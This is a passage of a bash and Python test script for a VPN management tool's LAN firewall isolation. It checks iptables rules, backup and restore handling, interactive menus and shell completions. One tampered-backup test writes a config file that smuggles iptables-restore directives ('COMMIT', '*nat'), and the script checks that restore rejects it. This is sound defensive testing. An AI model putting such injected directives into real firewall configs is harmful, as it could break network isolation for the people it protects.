  PATH="$LAN_BIN:$PATH" PIAWG_DIR="$LAN_FRESH_DIR" PIAWG_NO_SUDO=1 PIAWG_SKIP_SYNC=0 PIAWG_TEST_LAN_FIREWALL=1 REAL_AWG="$MOCK_AWG" \
  run_pty 10 "" "$PIAWG_BIN" -lan -default deny
)
echo "$pty_lock_cancel" | grep -q "WARNING: No enabled client currently has full LAN access" || fail "v2.0: missing lockout warning in PTY"
grep -qx "default=allow" "$LAN_FRESH_DIR/lan-access.conf" || fail "v2.0: empty Enter on lockout warning did not default to No"
run_lan_v2 -lan -default deny -y >/dev/null
grep -qx "default=deny" "$LAN_FRESH_DIR/lan-access.conf" || fail "v2.0: -default deny -y did not apply"

# Re-enable my-phone (-on) -> immediately restores live IPv4 & IPv6 allow rules
run_lan_v2 -on my-phone -y >/dev/null
grep -q '"-s 10.8.1.2/32 -j RETURN"' "$LAN_STATE4" || fail "v2.0: -on did not restore my-phone IPv4 full rule"
grep -q '"-s fd00:10:8:1::2/128 -j RETURN"' "$LAN_STATE6" || fail "v2.0: -on did not restore my-phone IPv6 full rule"

# Custom non-RFC1918 PIAWG_SUBNET (198.18.55.0/24) dynamically appended to Rule 4 and accepted in -allow
CUST_SUB_DIR="$TMP_ROOT/lan_v2_cust_sub"
CUST_STATE="$TMP_ROOT/lan_v2_cust_ipt.json"
PIAWG_ENTRYPOINT_INIT_ONLY=1 PIAWG_DIR="$CUST_SUB_DIR" PIAWG_HOST="vpn.example.com" PIAWG_SUBNET="198.18.55" PIAWG_IPV6_BLOCK="0" REAL_AWG="$MOCK_AWG" \
  "$ENTRYPOINT_BIN" >/dev/null
SCOPE_IPT_STATE="$CUST_STATE" PATH="$SCOPE_BIN:$PATH" PIAWG_DIR="$CUST_SUB_DIR" PIAWG_NO_SUDO=1 PIAWG_SKIP_SYNC=0 PIAWG_TEST_LAN_FIREWALL=1 REAL_AWG="$MOCK_AWG" \
  "$PIAWG_BIN" -a -n peerA -y >/dev/null
SCOPE_IPT_STATE="$CUST_STATE" PATH="$SCOPE_BIN:$PATH" PIAWG_DIR="$CUST_SUB_DIR" PIAWG_NO_SUDO=1 PIAWG_SKIP_SYNC=0 PIAWG_TEST_LAN_FIREWALL=1 REAL_AWG="$MOCK_AWG" \
  "$PIAWG_BIN" -a -n peerB -y >/dev/null
SCOPE_IPT_STATE="$CUST_STATE" PATH="$SCOPE_BIN:$PATH" PIAWG_DIR="$CUST_SUB_DIR" PIAWG_NO_SUDO=1 PIAWG_SKIP_SYNC=0 PIAWG_TEST_LAN_FIREWALL=1 REAL_AWG="$MOCK_AWG" \
  "$PIAWG_BIN" -lan -allow peerA 198.18.55.3:22/tcp >/dev/null
grep -q '"-p tcp -d 198.18.55.0/24 -j REJECT --reject-with tcp-reset"' "$CUST_STATE" || \
  fail "v2.0: custom non-RFC1918 VPN subnet 198.18.55.0/24 missing tcp-reset rule in Rule 4"
grep -q '"-d 198.18.55.0/24 -j REJECT --reject-with icmp-admin-prohibited"' "$CUST_STATE" || \
  fail "v2.0: custom non-RFC1918 VPN subnet 198.18.55.0/24 not dynamically blocked in Rule 4"
grep -q '"-s 198.18.55.2/32 -d 198.18.55.3/32 -p tcp -m tcp --dport 22 -j RETURN"' "$CUST_STATE" || \
  fail "v2.0: peer-to-peer allow rule in custom VPN subnet missing"
pass "[LAN/Firewall] Apply atomic iptables/ip6tables reload, DOCKER-USER hooks, -sync DNS, -off/-on, lockout guard, and -d drift"

# 44e. Backup/Restore Matrix (v2.0+ vs v1.x vs PiVPN vs tampered lan-access.conf), Interactive -lan PTY Menu & Bash Completions
run_lan_v2 -bk >/dev/null
v2_bk=$(ls -1t "$LAN_FRESH_DIR/backups"/piawg-backup-*.tgz | head -n1)
tar -tzf "$v2_bk" | grep -q "lan-access.conf" || fail "v2.0: piawg -bk did not archive lan-access.conf"

# Create a v1.x backup (strip lan-access.conf from v2_bk) and a tampered lan-access.conf archive
python3 - "$v2_bk" "$LAN_FRESH_DIR/backups/v1x-legacy.tgz" "$LAN_FRESH_DIR/backups/tampered-lan.tgz" << 'PY'
import io, tarfile, sys

src_tgz, v1_tgz, bad_tgz = sys.argv[1:4]
with tarfile.open(src_tgz, "r:gz") as src, tarfile.open(v1_tgz, "w:gz") as out1, tarfile.open(bad_tgz, "w:gz") as out_bad:
    for m in src.getmembers():
        data = src.extractfile(m).read() if m.isfile() else None
        if m.name.endswith("/lan-access.conf") or m.name == "lan-access.conf":
            ti = tarfile.TarInfo(m.name)
            bad_bytes = b"default=deny\nmy-phone full\nCOMMIT\n*nat\n"
            ti.size = len(bad_bytes)
            ti.mode = 0o600
            out_bad.addfile(ti, io.BytesIO(bad_bytes))
            continue
        ti1 = tarfile.TarInfo(m.name)
        ti1.type = m.type
        ti1.mode = m.mode
        ti1.size = m.size
        out1.addfile(ti1, io.BytesIO(data) if data is not None else None)

        ti2 = tarfile.TarInfo(m.name)
        ti2.type = m.type
        ti2.mode = m.mode
        ti2.size = m.size
        out_bad.addfile(ti2, io.BytesIO(data) if data is not None else None)
PY

# Tampered lan-access.conf must fail restore validation without mutating live lan-access.conf
cp "$LAN_FRESH_DIR/lan-access.conf" "$TMP_ROOT/lan.before_bad_rs"
if run_lan_v2 -rs tampered-lan.tgz -y &>/dev/null; then
  fail "v2.0: piawg -rs accepted tampered lan-access.conf!"
fi
diff -u "$TMP_ROOT/lan.before_bad_rs" "$LAN_FRESH_DIR/lan-access.conf" || fail "v2.0: failed tampered restore mutated lan-access.conf"

# Restoring v1.x backup (no lan-access.conf) MUST clear old rules and write default=allow + flush PIAWG_LAN_awg0
run_lan_v2 -rs v1x-legacy.tgz -y -force >/dev/null
[[ "$(cat "$LAN_FRESH_DIR/lan-access.conf")" == "default=allow" ]] || \
  fail "v2.0: restoring v1.x backup did not clear old rules and set default=allow (got: $(cat "$LAN_FRESH_DIR/lan-access.conf"))"
python3 -c 'import json, sys; st=json.load(open(sys.argv[1])); assert st["filter"]["PIAWG_LAN_awg0"] == [], st["filter"]["PIAWG_LAN_awg0"]' "$LAN_STATE4" || \
  fail "v2.0: restoring v1.x backup did not flush live PIAWG_LAN_awg0 chain"

# Restoring v2.0+ backup restores exact policy (default=deny) and rules
run_lan_v2 -rs "$(basename "$v2_bk")" -y -force >/dev/null
grep -qx "default=deny" "$LAN_FRESH_DIR/lan-access.conf" && grep -qx "my-phone full" "$LAN_FRESH_DIR/lan-access.conf" && \
  grep -qx "friend2 192.168.1.50:8096/tcp" "$LAN_FRESH_DIR/lan-access.conf" || \
  fail "v2.0: restoring v2.0 backup did not restore exact lan-access.conf"

# Restoring PiVPN backup onto v2.0 server with existing deny rules MUST also clear old rules and set default=allow
cp "$M34_DIR/backups/pivpn-m34.tgz" "$LAN_FRESH_DIR/backups/pivpn-m34.tgz"
run_lan_v2 -rs pivpn-m34.tgz -y -force >/dev/null
[[ "$(cat "$LAN_FRESH_DIR/lan-access.conf")" == "default=allow" ]] || \
  fail "v2.0: restoring PiVPN backup did not clear old rules and set default=allow"
# Restore back to v2_bk for PTY & completion checks (and simulate PostUp restart after need_restart=1 restore)
run_lan_v2 -rs "$(basename "$v2_bk")" -y -force >/dev/null
while IFS= read -r _up_line; do
  _up_cmd="${_up_line#*=}"
  _up_cmd="${_up_cmd//%i/awg0}"
  PATH="$LAN_BIN:$PATH" bash -c "$_up_cmd"
done < <(grep -E '^PostUp[[:space:]]*=' "$LAN_FRESH_DIR/awg0.conf")
run_lan_v2 -sync >/dev/null

# Interactive PTY test for `piawg -lan` submenu (alt-screen redraw, compact 1-line summary on entry, no full table on entry/after actions, option 1 on-demand overview + pause, q rejected, inspect detail, toggle default policy, Enter exits cleanly)
python3 - "$PIAWG_BIN" "$LAN_FRESH_DIR" "$MOCK_AWG" << 'PY' || fail "v2.0: interactive piawg -lan PTY test failed"
import os, pty, select, subprocess, sys, time

piawg, lan_dir, mock_awg = sys.argv[1:4]
env = os.environ.copy()
env.update({
    "NO_COLOR": "1",
    "TERM": "xterm-256color",
    "PIAWG_DIR": lan_dir,
    "PIAWG_NO_SUDO": "1",
    "PIAWG_SKIP_SYNC": "1",
    "REAL_AWG": mock_awg,
})
env.pop("PIAWG_NO_ALT_SCREEN", None)

def read_until(fd, proc, needle, buf=b"", timeout=6.0):
    deadline = time.monotonic() + timeout
    while time.monotonic() < deadline:
        if needle in buf:
            return buf
        r, _, _ = select.select([fd], [], [], 0.1)
        if r:
            try:
                chunk = os.read(fd, 4096)
            except OSError:
                break
            if not chunk:
                break
            buf += chunk
        elif proc.poll() is not None:
            break
    raise AssertionError(f"Timed out waiting for {needle!r}; got:\n{buf.decode('utf-8', 'replace')}")

m_fd, s_fd = pty.openpty()
proc = subprocess.Popen([piawg, "-lan"], stdin=s_fd, stdout=s_fd, stderr=s_fd, env=env, close_fds=True, start_new_session=True)
os.close(s_fd)
buf = b""
try:
    buf = read_until(m_fd, proc, b"Select action (1-7, Enter to exit): ", buf)
    assert b"\x1b[?1049h" in buf and b"\x1b[H\x1b[2J" in buf, f"Missing alt-screen enter/redraw on -lan entry:\n{buf!r}"
    txt = buf.decode("utf-8", "replace")
    assert "::: LAN Access Management :::" in txt, f"LAN menu header missing:\n{txt}"
    assert "Default Policy: Deny (WAN-only)" in txt and "Internal DNS:   " in txt and "Internal DNS (per-client):" not in txt and "Clients (3):    1 Full | 1 Limited | 1 None" in txt, f"Compact summary missing on entry:\n{txt}"
    assert "1) Show all clients" in txt, f"Show all clients menu item missing:\n{txt}"
    assert "LAN Access" not in txt.replace("::: LAN Access Management :::", ""), f"Full overview table should NOT print on interactive entry:\n{txt}"

    # Reject 'q'
    buf = b""
    os.write(m_fd, b"q\n")
    buf = read_until(m_fd, proc, b"Select action (1-7, Enter to exit): ", buf)
    assert "Invalid selection. Enter 1-7" in buf.decode("utf-8", "replace")

    # Option 1 -> Show all clients (prints full 4-column overview table on demand, pauses, then redraws compact summary + menu)
    buf = b""
    os.write(m_fd, b"1\n")
    buf = read_until(m_fd, proc, b"Press Enter to continue...", buf)
    otxt = buf.decode("utf-8", "replace")
    assert "\x1b[H\x1b[2J" in otxt, f"Option 1 did not redraw screen:\n{otxt!r}"
    assert "::: LAN Access Overview :::" in otxt and "Default Policy: Deny (WAN-only)" in otxt and "LAN Access" in otxt and "friend2" in otxt, f"On-demand overview missing:\n{otxt}"
    buf = b""
    os.write(m_fd, b"\n")
    buf = read_until(m_fd, proc, b"Select action (1-7, Enter to exit): ", buf)
    mtxt = buf.decode("utf-8", "replace")
    assert "\x1b[H\x1b[2J" in mtxt and "Default Policy: Deny (WAN-only)" in mtxt and "Clients (3):    1 Full | 1 Limited | 1 None" in mtxt, f"Compact summary missing after overview:\n{mtxt}"

    # Option 2 -> continuous in-place inspect loop (3 -> 1 without stacking, then bare Enter returns to -lan)
    import fcntl, struct, termios
    fcntl.ioctl(m_fd, termios.TIOCSWINSZ, struct.pack("HHHH", 30, 80, 0, 0))
    buf = b""
    os.write(m_fd, b"2\n")
    buf = read_until(m_fd, proc, b"Select client to inspect (Enter to return): ", buf)
    ptxt = buf.decode("utf-8", "replace")
    assert "\x1b[H\x1b[2J" in ptxt and "::: Inspect Client Details :::" in ptxt, f"Picker did not redraw with header:\n{ptxt!r}"
    assert "LAN: Full" in ptxt and "LAN: None" in ptxt and "LAN: Limited (2)" in ptxt, f"Picker missing live LAN status tags:\n{ptxt}"
    buf = b""
    os.write(m_fd, b"3\n")
    buf = read_until(m_fd, proc, b"Select client to inspect (Enter to return): ", buf)
    dtxt = buf.decode("utf-8", "replace")
    assert "1) my-phone" in dtxt and "Client:         friend2" in dtxt and "192.168.1.50:8096/tcp" in dtxt, f"Inline detail view missing:\n{dtxt}"
    assert "Default Policy:" not in dtxt, f"Full overview table should NOT reprint after inspect:\n{dtxt}"
    buf = b""
    os.write(m_fd, b"1\n")
    buf = read_until(m_fd, proc, b"Select client to inspect (Enter to return): ", buf)
    dtxt2 = buf.decode("utf-8", "replace")
    assert "Client:         my-phone" in dtxt2 and "Client:         friend2" not in dtxt2, f"Second inspect did not replace in place:\n{dtxt2}"
    buf = b""
    os.write(m_fd, b"\n")
    buf = read_until(m_fd, proc, b"Select action (1-7, Enter to exit): ", buf)

    # Option 7 -> retry on invalid input, switch default to allow -> concise feedback + pause + adapted allow summary without full table, then restore to deny
    buf = b""
    os.write(m_fd, b"7\n")
    buf = read_until(m_fd, proc, b"Select default policy (1-2, Enter to cancel): ", buf)
    pol_menu = buf.decode("utf-8", "replace")
    assert "1) Deny  —" in pol_menu and "2) Allow —" in pol_menu, f"Toggle Default LAN Policy menu labels mismatch:\n{pol_menu}"
    buf = b""
    os.write(m_fd, b"q\n")
    buf = read_until(m_fd, proc, b"Select default policy (1-2, Enter to cancel): ", buf)
    assert "Invalid policy selection 'q'." in buf.decode("utf-8", "replace"), f"Option 7 did not retry on invalid input:\n{buf!r}"
    buf = b""
    os.write(m_fd, b"2\n")
    buf = read_until(m_fd, proc, b"Press Enter to continue...", buf)
    atxt = buf.decode("utf-8", "replace")
    assert "Default LAN policy set to: Allow" in atxt, f"Allow confirmation missing:\n{atxt}"
    buf = b""
    os.write(m_fd, b"\n")
    buf = read_until(m_fd, proc, b"Select action (1-7, Enter to exit): ", buf)
    stxt = buf.decode("utf-8", "replace")
    assert "Default Policy: Allow (isolation paused)" in stxt and "Clients (3):    Open (saved: 1 Full, 1 Limited)" in stxt, f"Adapted allow summary missing:\n{stxt}"
    assert "LAN Access" not in stxt.replace("::: LAN Access Management :::", ""), f"Full overview table should NOT reprint after -default:\n{stxt}"

    buf = b""
    os.write(m_fd, b"7\n")
    buf = read_until(m_fd, proc, b"Select default policy (1-2, Enter to cancel): ", buf)
    buf = b""
    os.write(m_fd, b"1\n")
    buf = read_until(m_fd, proc, b"Press Enter to continue...", buf)
    buf = b""
    os.write(m_fd, b"\n")
    buf = read_until(m_fd, proc, b"Select action (1-7, Enter to exit): ", buf)
    assert "Default Policy: Deny (WAN-only)" in buf.decode("utf-8", "replace")

    # Empty Enter exits cleanly and restores main screen
    buf = b""
    os.write(m_fd, b"\n")
    assert proc.wait(timeout=5) == 0
    tail = b""
    while True:
        r, _, _ = select.select([m_fd], [], [], 0.1)
        if not r:
            break
        try:
            c = os.read(m_fd, 4096)
        except OSError:
            break
        if not c:
            break
        tail += c
    assert b"\x1b[?1049l" in tail, f"Missing alt-screen restore on -lan exit:\n{tail!r}"
finally:
    if proc.poll() is None:
        proc.kill()
        proc.wait(timeout=2)
    os.close(m_fd)
PY

# Bash completion checks for -lan, -a -full, and -lan -default
bash -c '
  set -e
  source "$1"
  COMP_WORDS=(piawg -); COMP_CWORD=1; _piawg
  printf "%s\n" "${COMPREPLY[@]}" | grep -qx -- "-lan"
  COMP_WORDS=(piawg -a -); COMP_CWORD=2; _piawg
  printf "%s\n" "${COMPREPLY[@]}" | grep -qx -- "-full"
  COMP_WORDS=(piawg -lan -); COMP_CWORD=2; _piawg
  printf "%s\n" "${COMPREPLY[@]}" | grep -qx -- "-allow"
  printf "%s\n" "${COMPREPLY[@]}" | grep -qx -- "-default"
  COMP_WORDS=(piawg -lan -default ""); COMP_CWORD=3; _piawg
  printf "%s\n" "${COMPREPLY[@]}" | grep -qx -- "deny"
  printf "%s\n" "${COMPREPLY[@]}" | grep -qx -- "allow"
  COMP_WORDS=(piawg -lan -allow -); COMP_CWORD=3; _piawg
  printf "%s\n" "${COMPREPLY[@]}" | grep -qx -- "-all"
  COMP_WORDS=(piawg -lan -deny -); COMP_CWORD=3; _piawg
  printf "%s\n" "${COMPREPLY[@]}" | grep -qx -- "-all"
' _ "$ROOT_DIR/completions/piawg" || fail "v2.0: bash completion check for -lan / -a -full failed"
pass "[LAN/Restore] Handle v2.0/v1.x/PiVPN/tampered restore matrix, interactive -lan PTY menu, and bash completions"

# 44f. Global LAN allow rules (-all / @all, structural separation from bare all/global client names, firewall, piawg -d, restore, interactive PTY)
# Error handling for -all
if run_lan_v2 -lan -allow -all &>/dev/null; then
  fail "v2.0: -lan -allow -all without target should fail"
fi
if run_lan_v2 -lan -deny -all &>/dev/null; then
  fail "v2.0: -lan -deny -all without target should fail"
fi
if run_lan_v2 -lan -full -all &>/dev/null; then
  fail "v2.0: -lan -full -all should be rejected"
fi
if run_lan_v2 -lan -reset -all &>/dev/null; then
  fail "v2.0: -lan -reset -all should be rejected"
fi
if run_lan_v2 -lan -all &>/dev/null; then
  fail "v2.0: -lan -all without -allow/-deny should be rejected"
fi
if run_lan_v2 -lan -allow -all 8.8.8.8 &>/dev/null; then
  fail "v2.0: -lan -allow -all accepted public IP 8.8.8.8"
fi

# Bare positional 'all' and 'global' remain valid ordinary client names
run_lan_v2 -a -n all -y >/dev/null || fail "v2.0: piawg -a -n all should succeed (no reserved-word ban)"
run_lan_v2 -a -n global -y >/dev/null || fail "v2.0: piawg -a -n global should succeed (no reserved-word ban)"
run_lan_v2 -lan -allow all 192.168.1.90:80/tcp >/dev/null || fail "v2.0: -lan -allow all <target> failed"
run_lan_v2 -lan -allow global 192.168.1.91:80/tcp >/dev/null || fail "v2.0: -lan -allow global <target> failed"
grep -qx "all 192.168.1.90:80/tcp" "$LAN_FRESH_DIR/lan-access.conf" || fail "v2.0: bare 'all' was not stored as per-client rule"
grep -qx "global 192.168.1.91:80/tcp" "$LAN_FRESH_DIR/lan-access.conf" || fail "v2.0: bare 'global' was not stored as per-client rule"
! grep -q "^@all " "$LAN_FRESH_DIR/lan-access.conf" || fail "v2.0: bare 'all'/'global' unexpectedly wrote @all rule"

# Add global allow targets with -all flag
run_lan_v2 -lan -allow -all 192.168.1.12:443/tcp 192.168.1.20 >/dev/null
grep -qx "@all 192.168.1.12:443/tcp" "$LAN_FRESH_DIR/lan-access.conf" || fail "v2.0: @all port target missing in lan-access.conf"
grep -qx "@all 192.168.1.20/32" "$LAN_FRESH_DIR/lan-access.conf" || fail "v2.0: @all host target missing in lan-access.conf"

# Verify source-less global rules in PIAWG_LAN_awg0 before REJECT rules (and no per-client duplication)
python3 - "$LAN_STATE4" << 'PY' || fail "v2.0: global firewall rules verification failed"
import json, sys
s4 = json.load(open(sys.argv[1]))
chain = s4["filter"]["PIAWG_LAN_awg0"]
r1 = "-d 192.168.1.12/32 -p tcp -m tcp --dport 443 -j RETURN"
r2 = "-d 192.168.1.20/32 -j RETURN"
assert chain.count(r1) == 1, f"Expected exactly 1 source-less rule for 192.168.1.12:443/tcp, got:\n{chain}"
assert chain.count(r2) == 1, f"Expected exactly 1 source-less rule for 192.168.1.20/32, got:\n{chain}"
first_reject = next(i for i, r in enumerate(chain) if " -j REJECT " in r)
assert chain.index(r1) < first_reject and chain.index(r2) < first_reject, f"Global rules not before REJECT:\n{chain}"
PY

# Verify piawg -d reports in-sync with global rules active
cp "$LAN_FRESH_DIR/awg0.conf" "$OBFS_LIVE_CONF"
lan_dbg_global=$(
  PATH="$LAN_BIN:$PATH" OBFS_LIVE_CONF="$OBFS_LIVE_CONF" \
  PIAWG_DIR="$LAN_FRESH_DIR" REAL_AWG="$LAN_BIN/awg" "$PIAWG_BIN" -d 2>&1
) || fail "v2.0: piawg -d failed with global LAN rules: $lan_dbg_global"
echo "$lan_dbg_global" | grep -q "Zero Trust LAN isolation active (PIAWG_LAN_awg0 & PIAWG_LAN_IN_awg0 in sync with lan-access.conf)" || \
  fail "v2.0: piawg -d false drift with global LAN rules: $lan_dbg_global"

# Verify docker/entrypoint.sh startup compilation produces identical global rules
PATH="$LAN_BIN:$PATH" \
PIAWG_ENTRYPOINT_INIT_ONLY=1 PIAWG_TEST_LAN_FIREWALL=1 \
PIAWG_CLI_BIN="$PIAWG_BIN" PIAWG_DIR="$LAN_FRESH_DIR" REAL_AWG="$MOCK_AWG" \
  "$ENTRYPOINT_BIN" >/dev/null
lan_dbg_startup=$(
  PATH="$LAN_BIN:$PATH" OBFS_LIVE_CONF="$OBFS_LIVE_CONF" \
  PIAWG_DIR="$LAN_FRESH_DIR" REAL_AWG="$LAN_BIN/awg" "$PIAWG_BIN" -d 2>&1
) || fail "v2.0: piawg -d failed after entrypoint startup compilation: $lan_dbg_startup"
echo "$lan_dbg_startup" | grep -q "Zero Trust LAN isolation active (PIAWG_LAN_awg0 & PIAWG_LAN_IN_awg0 in sync with lan-access.conf)" || \
  fail "v2.0: entrypoint startup compilation drifted from lan-access.conf: $lan_dbg_startup"

# Verify overview and detail display global targets
ov_glob=$(run_lan_v2 -lan | cat)
echo "$ov_glob" | grep -Fxq "Global Allow:   192.168.1.12:443/tcp, 192.168.1.20/32" || \
  fail "v2.0: -lan overview missing Global Allow line:\n$ov_glob"

# Verify backup & restore with @all (and rejection of tampered '@all full')
run_lan_v2 -bk >/dev/null
v2_glob_bk=$(ls -t "$LAN_FRESH_DIR/backups"/piawg-backup-*.tgz | head -n 1)
python3 - "$v2_glob_bk" "$LAN_FRESH_DIR/backups/tampered-global-full.tgz" << 'PY'
import io, sys, tarfile
src_tgz, dst_tgz = sys.argv[1:3]
with tarfile.open(src_tgz, "r:gz") as zin, tarfile.open(dst_tgz, "w:gz") as zout:
    for m in zin.getmembers():
        data = zin.extractfile(m).read() if m.isfile() else None
        if m.name.endswith("/lan-access.conf") or m.name == "lan-access.conf":
            bad = b"default=deny\n@all full\n"
            mi = tarfile.TarInfo(m.name)
            mi.size = len(bad)
            mi.mode = 0o600
            zout.addfile(mi, io.BytesIO(bad))
        else:
            zout.addfile(m, io.BytesIO(data) if data is not None else None)
PY
if run_lan_v2 -rs tampered-global-full.tgz -y &>/dev/null; then
  fail "v2.0: piawg -rs accepted tampered '@all full' in lan-access.conf!"
fi
run_lan_v2 -lan -deny -all 192.168.1.20 >/dev/null
! grep -q "@all 192.168.1.20/32" "$LAN_FRESH_DIR/lan-access.conf" || fail "v2.0: -deny -all did not remove 192.168.1.20/32"
grep -qx "@all 192.168.1.12:443/tcp" "$LAN_FRESH_DIR/lan-access.conf" || fail "v2.0: -deny -all removed wrong global target"
run_lan_v2 -rs "$(basename "$v2_glob_bk")" -y -force >/dev/null
grep -qx "@all 192.168.1.12:443/tcp" "$LAN_FRESH_DIR/lan-access.conf" && grep -qx "@all 192.168.1.20/32" "$LAN_FRESH_DIR/lan-access.conf" || \
  fail "v2.0: piawg -rs did not restore @all global rules"

# Remove all global targets via CLI, then test interactive PTY menu options 4 & 5 with '0) All clients (global)'
run_lan_v2 -lan -deny -all 192.168.1.12:443/tcp 192.168.1.20 >/dev/null
! grep -q "^@all " "$LAN_FRESH_DIR/lan-access.conf" || fail "v2.0: -deny -all failed to clear all global targets"

python3 - "$PIAWG_BIN" "$LAN_FRESH_DIR" "$MOCK_AWG" << 'PY' || fail "v2.0: interactive global LAN PTY test failed"
import os, pty, select, subprocess, sys, time

piawg, lan_dir, mock_awg = sys.argv[1:4]
env = os.environ.copy()
env.update({
    "NO_COLOR": "1",
    "TERM": "xterm-256color",
    "PIAWG_DIR": lan_dir,
    "PIAWG_NO_SUDO": "1",
    "PIAWG_SKIP_SYNC": "1",
    "REAL_AWG": mock_awg,
})
env.pop("PIAWG_NO_ALT_SCREEN", None)

def read_until(fd, proc, needle, buf=b"", timeout=6.0):
    deadline = time.monotonic() + timeout
    while time.monotonic() < deadline:
        if needle in buf:
            return buf
        r, _, _ = select.select([fd], [], [], 0.1)
        if r:
            try:
                chunk = os.read(fd, 4096)
            except OSError:
                break
            if not chunk:
                break
            buf += chunk
        elif proc.poll() is not None:
            break
    raise AssertionError(f"Timed out waiting for {needle!r}; got:\n{buf.decode('utf-8', 'replace')}")

m_fd, s_fd = pty.openpty()
proc = subprocess.Popen([piawg, "-lan"], stdin=s_fd, stdout=s_fd, stderr=s_fd, env=env, close_fds=True, start_new_session=True)
os.close(s_fd)
buf = b""
try:
    buf = read_until(m_fd, proc, b"Select action (1-7, Enter to exit): ", buf)

    # Option 5 when no global targets exist: '0) All clients (global)' must NOT appear; bare Enter returns cleanly with redraw and no ::: Cancelled.
    buf = b""
    os.write(m_fd, b"5\n")
    buf = read_until(m_fd, proc, b"Select client to remove LAN target(s) (Enter to return): ", buf)
    t5_empty = buf.decode("utf-8", "replace")
    assert "0) All clients (global)" not in t5_empty, f"Option 5 should hide 0) when no global targets exist:\n{t5_empty}"
    buf = b""
    os.write(m_fd, b"\n")
    buf = read_until(m_fd, proc, b"Select action (1-7, Enter to exit): ", buf)
    t5_cancel = buf.decode("utf-8", "replace")
    assert "\x1b[H\x1b[2J" in t5_cancel, f"Picker return did not redraw -lan menu:\n{t5_cancel!r}"
    assert "::: Cancelled." not in t5_cancel, f"Alt-screen picker return should not print ::: Cancelled.:\n{t5_cancel}"
    assert "Press Enter to continue..." not in t5_cancel, f"Alt-screen picker return should not pause:\n{t5_cancel}"

    # Option 4: continuous loop with '0) All clients (global)' -> select 0 -> add 192.168.1.12:443/tcp -> inline result -> bare Enter returns to -lan menu
    buf = b""
    os.write(m_fd, b"4\n")
    buf = read_until(m_fd, proc, b"Select client to add allowed LAN target(s) (Enter to return): ", buf)
    t4 = buf.decode("utf-8", "replace")
    assert "0) All clients (global)" in t4, f"Option 4 missing 0) All clients (global):\n{t4}"
    buf = b""
    os.write(m_fd, b"0\n")
    buf = read_until(m_fd, proc, b"Enter to cancel): ", buf)
    t4_step2 = buf.decode("utf-8", "replace")
    assert "Current allowed targets: None" in t4_step2, f"Option 4 Step 2 missing existing targets info:\n{t4_step2}"
    buf = b""
    os.write(m_fd, b"192.168.1.12:443/tcp\n")
    buf = read_until(m_fd, proc, b"Select client to add allowed LAN target(s) (Enter to return): ", buf)
    t4_inline = buf.decode("utf-8", "replace")
    assert "Press Enter to continue..." not in t4_inline, f"Option 4 should stay in inline loop without pause:\n{t4_inline}"
    assert "192.168.1.12:443/tcp" in t4_inline, f"Option 4 inline result missing target:\n{t4_inline}"
    buf = b""
    os.write(m_fd, b"\n")
    buf = read_until(m_fd, proc, b"Select action (1-7, Enter to exit): ", buf)
    t4_done = buf.decode("utf-8", "replace")
    assert "Global Allow:   192.168.1.12:443/tcp" in t4_done, f"Header summary missing Global Allow:\n{t4_done}"

    # Option 5: '0) All clients (global)' now appears -> select 0 -> remove target 1 -> inline result & 0) disappears immediately -> bare Enter returns to -lan menu
    buf = b""
    os.write(m_fd, b"5\n")
    buf = read_until(m_fd, proc, b"Select client to remove LAN target(s) (Enter to return): ", buf)
    t5 = buf.decode("utf-8", "replace")
    assert "0) All clients (global)" in t5, f"Option 5 missing 0) All clients (global) when global targets exist:\n{t5}"
    buf = b""
    os.write(m_fd, b"0\n")
    buf = read_until(m_fd, proc, b"Enter target number(s) or value(s) to remove (Enter to cancel): ", buf)
    assert "1) 192.168.1.12:443/tcp" in buf.decode("utf-8", "replace")
    buf = b""
    os.write(m_fd, b"1\n")
    buf = read_until(m_fd, proc, b"Select client to remove LAN target(s) (Enter to return): ", buf)
    t5_done = buf.decode("utf-8", "replace")
    assert "Press Enter to continue..." not in t5_done, f"Option 5 should stay in inline loop without pause:\n{t5_done}"
    assert "Removed last global LAN target" in t5_done, f"Global remove confirmation missing:\n{t5_done}"
    assert "0) All clients (global)" not in t5_done, f"Option 5 did not dynamically hide 0) after removing last global target:\n{t5_done}"
    buf = b""
    os.write(m_fd, b"\n")
    buf = read_until(m_fd, proc, b"Select action (1-7, Enter to exit): ", buf)
    t5_menu = buf.decode("utf-8", "replace")
    assert "Global Allow:" not in t5_menu, f"Global Allow should disappear once cleared:\n{t5_menu}"

    os.write(m_fd, b"\n")
    assert proc.wait(timeout=5) == 0
finally:
    if proc.poll() is None:
        proc.kill()
        proc.wait(timeout=2)
    os.close(m_fd)
PY
pass "[LAN/Global] Support global -all/@all rules, bare client name separation, firewall sync, -d, restore, and PTY menu"

# 44g. Sub-menu alt-screen redraw on cancel/navigation, tall-output pager, unified spacing & 10+ number alignment
ALIGN_DIR="$TMP_ROOT/lan_align_test"
PIAWG_ENTRYPOINT_INIT_ONLY=1 PIAWG_DIR="$ALIGN_DIR" PIAWG_HOST="vpn.example.com" PIAWG_PORT="443" PIAWG_DNS1="1.1.1.1" REAL_AWG="$MOCK_AWG" "$ENTRYPOINT_BIN" >/dev/null
for i in $(seq -w 1 12); do
  PIAWG_DIR="$ALIGN_DIR" PIAWG_NO_SUDO=1 PIAWG_SKIP_SYNC=1 REAL_AWG="$MOCK_AWG" "$PIAWG_BIN" -a -n "dev${i}" -y >/dev/null
done
PIAWG_DIR="$ALIGN_DIR" PIAWG_NO_SUDO=1 PIAWG_SKIP_SYNC=1 REAL_AWG="$MOCK_AWG" "$PIAWG_BIN" -lan -allow -all 192.168.1.50:80/tcp >/dev/null

python3 - "$PIAWG_BIN" "$ALIGN_DIR" "$MOCK_AWG" << 'PY' || fail "sub-menu redraw, spacing, and 10+ alignment PTY test failed"
import fcntl, os, pty, re, select, struct, subprocess, sys, termios, time

piawg, align_dir, mock_awg = sys.argv[1:4]
env = os.environ.copy()
env.update({
    "NO_COLOR": "1",
    "TERM": "xterm-256color",
    "PIAWG_DIR": align_dir,
    "PIAWG_NO_SUDO": "1",
    "PIAWG_SKIP_SYNC": "1",
    "REAL_AWG": mock_awg,
})
env.pop("PIAWG_NO_ALT_SCREEN", None)

def read_until(fd, proc, needle, buf=b"", timeout=6.0):
    deadline = time.monotonic() + timeout
    while time.monotonic() < deadline:
        if needle in buf:
            return buf
        r, _, _ = select.select([fd], [], [], 0.1)
        if r:
            try:
                chunk = os.read(fd, 4096)
            except OSError:
                break
            if not chunk:
                break
            buf += chunk
        elif proc.poll() is not None:
            break
    raise AssertionError(f"Timed out waiting for {needle!r}; got:\n{buf.decode('utf-8', 'replace')}")

def strip_ansi(s):
    return re.sub(r"\x1b\[[0-9;?]*[ -/]*[@-~]", "", s).replace("\r\n", "\n").replace("\r", "")

